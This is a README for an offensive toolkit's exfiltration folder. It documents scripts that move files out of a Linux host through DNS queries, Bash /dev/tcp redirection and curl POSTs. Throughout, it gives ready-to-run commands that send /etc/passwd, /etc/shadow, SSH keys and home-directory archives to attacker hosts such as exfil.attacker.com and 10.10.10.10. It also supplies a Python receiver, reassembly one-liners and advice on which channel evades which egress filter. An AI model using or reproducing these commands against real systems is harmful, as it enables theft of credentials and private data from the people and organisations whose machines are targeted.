# exfil/

Data exfiltration over three channels: DNS, raw TCP, and HTTP. All use tools present on any Linux install — `nslookup`, `/dev/tcp/`, and `curl`.

---

## Scripts

### `dns_exfil.sh` — Exfiltration over DNS queries

**ATT&CK:** T1048.003 — Exfiltration Over Alternative Protocol: Exfiltration Over DNS

Encodes a file as base64url and sends it in chunks as DNS queries to an attacker-controlled domain. Each chunk becomes a subdomain label — the data travels inside the query itself, not in the response. Effective when outbound TCP/UDP is blocked but DNS is permitted (common in corporate environments).

```bash
# Exfiltrate /etc/passwd
bash dns_exfil.sh /etc/passwd exfil.attacker.com

# Use a specific DNS server, 1s delay between queries
bash dns_exfil.sh -s 8.8.8.8 -r 1 /tmp/loot.tar.gz exfil.attacker.com

# Smaller chunks for restrictive DNS (default 45)
bash dns_exfil.sh -c 30 secret.txt exfil.attacker.com
```

**Output:**
```
[*] Exfiltrating /etc/passwd via DNS
[*] Encoded size: 2048 chars — 46 chunks of ~45
[*] Domain: *.exfil.attacker.com
[+] Exfiltration complete — 46 queries sent
[*] Reassemble on receiver:
    grep 'exfil.attacker.com' dns.log | grep -oP '^[^.]+' | sort -t- -k1,1n | tr -d '\n' | tr -- '-_' '+/' | base64 -d > recovered_file
```

**Receiver setup:**

You need a domain with an authoritative DNS server you control. All queries for `*.exfil.attacker.com` will hit your server. Capture with:

```bash
# tcpdump on attacker's DNS server
tcpdump -i eth0 -n udp port 53 -w dns_capture.pcap

# Or log with dnscat2, PowerDNS, or a simple Python DNS server
```

**Query format:** Each query is `<chunk>.<seq>-<total>.<domain>` — sequence numbers allow out-of-order reassembly if queries arrive non-sequentially.

**How it works:**

```bash
base64 -w0 "$FILE" | tr '+/' '-_'   # base64url (DNS-safe: no +, /, =)
```

Labels are split at `$CHUNK_SIZE` characters (default 45 — well under the 63-char DNS label limit). `nslookup` sends each label as a real query. Errors are suppressed (`|| true`) since NXDOMAIN is expected and still transmits the data.

---

### `tcp_exfil.sh` — Exfiltration via raw TCP (/dev/tcp)

**ATT&CK:** T1048 — Exfiltration Over C2 Channel

Pushes a file directly over a TCP connection using Bash's `/dev/tcp/` pseudo-device. Zero dependencies on the sender — no nc, no socat, no curl. Supports stdin piping for streaming archives.

```bash
# On receiver (run first)
nc -lvnp 4444 > /tmp/received_shadow

# Send
bash tcp_exfil.sh /etc/shadow 10.10.10.10 4444

# Binary file — base64 encode in transit
bash tcp_exfil.sh -b /tmp/loot.tar.gz 10.10.10.10 4444
# Decode on receiver: nc -lvnp 4444 | base64 -d > loot.tar.gz

# Stream a tar archive on-the-fly (no disk footprint)
tar czf - /home/user/.ssh | bash tcp_exfil.sh - 10.10.10.10 4444
```

**How it works:**
```bash
cat "$file" > /dev/tcp/$host/$port
```
A single redirection. Bash opens the TCP connection and streams the file's bytes directly. The receiver needs any listener (`nc`, Python socket, etc.) — only the sender needs Bash with `/dev/tcp/` support.

---

### `http_exfil.sh` — Exfiltration via HTTP POST

**ATT&CK:** T1048.002 — Exfiltration Over Web Service

Posts a file to a collector endpoint using `curl`. Blends in with normal web traffic. Supports multipart form upload (default) or raw base64 POST body. Handles stdin for streaming.

```bash
# Multipart upload (most compatible with web collectors)
bash http_exfil.sh /etc/passwd http://10.10.10.10:8080/collect

# Raw base64 body (simpler receiver parsing)
bash http_exfil.sh -b /tmp/loot.tar.gz http://10.10.10.10:8080/collect

# Custom field name and auth header
bash http_exfil.sh -n upload -H "Authorization: Bearer token" /etc/shadow http://collector/up

# Stream an archive
tar czf - /home | bash http_exfil.sh - http://10.10.10.10:8080/collect
```

**Receiver setup:**

```python
# Minimal Python collector — saves received files
import http.server, os

class Handler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0))
        data = self.rfile.read(n)
        with open('received', 'ab') as f:
            f.write(data)
        self.send_response(200)
        self.end_headers()
    def log_message(self, *args): pass

http.server.HTTPServer(('0.0.0.0', 8080), Handler).serve_forever()
```

---

## Choosing a channel

| Channel | Works when | Blends as | Receiver needs |
|---------|-----------|-----------|----------------|
| `dns_exfil.sh` | Only DNS outbound allowed | DNS traffic | Authoritative DNS server |
| `tcp_exfil.sh` | Raw TCP outbound allowed | C2 traffic | nc listener |
| `http_exfil.sh` | HTTP/HTTPS outbound allowed | Web traffic | Any HTTP server |
